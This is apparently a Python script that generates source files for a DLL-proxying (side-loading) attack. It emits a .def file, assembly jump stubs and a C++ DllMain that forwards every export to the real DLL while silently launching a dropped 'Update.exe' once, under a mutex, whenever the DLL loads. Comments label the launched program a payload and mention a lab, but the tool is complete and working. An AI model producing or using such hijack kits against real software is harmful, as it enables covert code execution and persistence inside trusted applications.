from __future__ import annotations


def write_def_file(path: str, dll_name: str, exports: list[tuple[str, int]]) -> None:
    with open(path, "w", encoding="utf-8") as file:
        file.write(f"LIBRARY {dll_name}\n")
        file.write("EXPORTS\n")
        for name, ordinal in exports:
            file.write(f"    {name} @{ordinal}\n")


def write_proxy_cpp(path: str, real_dll_path: str, exports: list[tuple[str, int]], escaped_exe_name: str="Update.exe") -> None:
    escaped_real_dll_path = real_dll_path.replace("\\", "\\\\")
    export_count = len(exports)

    with open(path, "w", encoding="utf-8") as file:
        file.write(
            f'''#include <windows.h>
                #include <iostream>

extern "C" FARPROC proxy_fns[{export_count}];

FARPROC proxy_fns[{export_count}] = {{ 0 }};

static HMODULE realDll = NULL;

// Named mutex: first opener keeps the handle open forever (intentional leak).
// While any process still holds it, later loads see ERROR_ALREADY_EXISTS and skip.
static const char kPayloadMutexName[] = "Local\\\\AutoCOM_ProxyPayload_Once";

// ------------------------------------------------------------
// Helper: build the full path to the dropped EXE (same folder as this DLL)
// ------------------------------------------------------------
static std::wstring GetPayloadExePath(HMODULE hModule, const wchar_t* exeName)
{{
    WCHAR dllPath[MAX_PATH] = {{0}};
    if (GetModuleFileNameW(hModule, dllPath, MAX_PATH) == 0)
        return L"";

    std::wstring fullPath(dllPath);
    size_t pos = fullPath.find_last_of(L"\\\\");
    if (pos != std::wstring::npos)
        fullPath.erase(pos + 1);      // keep the trailing backslash
    else
        return L"";

    fullPath += exeName;
    return fullPath;
}}

DWORD WINAPI LabThread(LPVOID lpParam)
{{
    HMODULE hModule = (HMODULE)lpParam;
    // Initialize startup and process information structures
    STARTUPINFOW si = {{ sizeof(si) }};
    PROCESS_INFORMATION pi;

    std::wstring appName = GetPayloadExePath(hModule, L"{escaped_exe_name}");
    if (appName.empty())
        return 1;

    // Attempt to create the process
    bool success = CreateProcessW(
        appName.c_str(),      // Application name
        NULL,         // Command line arguments
        NULL,         // Process handle not inheritable
        NULL,         // Thread handle not inheritable
        FALSE,        // Set handle inheritance to FALSE
        0,            // No creation flags
        NULL,         // Use parent's environment block
        NULL,         // Use parent's starting directory 
        &si,          // Pointer to STARTUPINFO
        &pi           // Pointer to PROCESS_INFORMATION
    );

    if (success) {{        
        // IMPORTANT: Close the handles if you don't need to track the process.
        // Failing to do this causes a resource leak in your application.
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }} else {{
        std::cerr << "Failed to launch calculator. Error: " << GetLastError() << std::endl;
    }}
    return 0;
}}

static void TryRunPayloadOnce(HMODULE hModule)
{{
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex)
    {{
        return;
    }}

    if (GetLastError() == ERROR_ALREADY_EXISTS)
    {{
        CloseHandle(hMutex);
        return;
    }}

    // Do not CloseHandle(hMutex): keep the mutex alive for this process lifetime.
    CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
}}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved)
{{
    if (reason == DLL_PROCESS_ATTACH)
    {{
        DisableThreadLibraryCalls(hModule);

        realDll = LoadLibraryA("{escaped_real_dll_path}");

        if (!realDll)
        {{
            return FALSE;
        }}

'''
        )

        for index, (name, _ordinal) in enumerate(exports):
            file.write(f'        proxy_fns[{index}] = GetProcAddress(realDll, "{name}");\n')

        file.write(
            '''
        TryRunPayloadOnce(hModule);
    }

    if (reason == DLL_PROCESS_DETACH)
    {
        if (realDll)
        {
            FreeLibrary(realDll);
        }
    }

    return TRUE;
}
'''
        )


def write_stubs_asm(path: str, exports: list[tuple[str, int]]) -> None:
    with open(path, "w", encoding="utf-8") as file:
        file.write("EXTERN proxy_fns:QWORD\n")
        file.write(".code\n\n")

        for index, (name, _ordinal) in enumerate(exports):
            offset = index * 8
            file.write(f"PUBLIC {name}\n")
            file.write(f"{name} PROC\n")
            file.write(f"    jmp QWORD PTR [proxy_fns + {offset}]\n")
            file.write(f"{name} ENDP\n\n")

        file.write("END\n")


def write_proxy_sources(
    dll_name: str,
    real_dll_path: str,
    exports: list[tuple[str, int]],
    output_dir: str = ".",
) -> None:
    write_def_file(f"{output_dir}/{dll_name}.def", dll_name, exports)
    write_proxy_cpp(f"{output_dir}/proxy.cpp", real_dll_path, exports, escaped_exe_name="Update.exe")
    write_stubs_asm(f"{output_dir}/stubs.asm", exports)

    print("[+] Generated proxy.cpp")
    print("[+] Generated stubs.asm")
    print(f"[+] Generated {dll_name}.def")
    print(f"[+] Total exports: {len(exports)}")
    print(f"[+] Real DLL path embedded: {real_dll_path}")
